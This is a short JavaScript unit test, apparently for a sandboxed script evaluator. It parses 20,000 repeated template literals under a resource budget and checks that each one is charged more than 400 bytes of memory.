test('memory: a template literal is counted at about what it holds', () => {
  const src = '`${a}`;'.repeat(20000);
  const b = SE.makeBudget({ maxMem: 1e10, maxSteps: 1e9, ms: 60000 });
  L.JsEval.parseProgram(src, b);
  assert.ok(b.mem / 20000 > 400, 'bytes a template: ' + Math.round(b.mem / 20000));
});

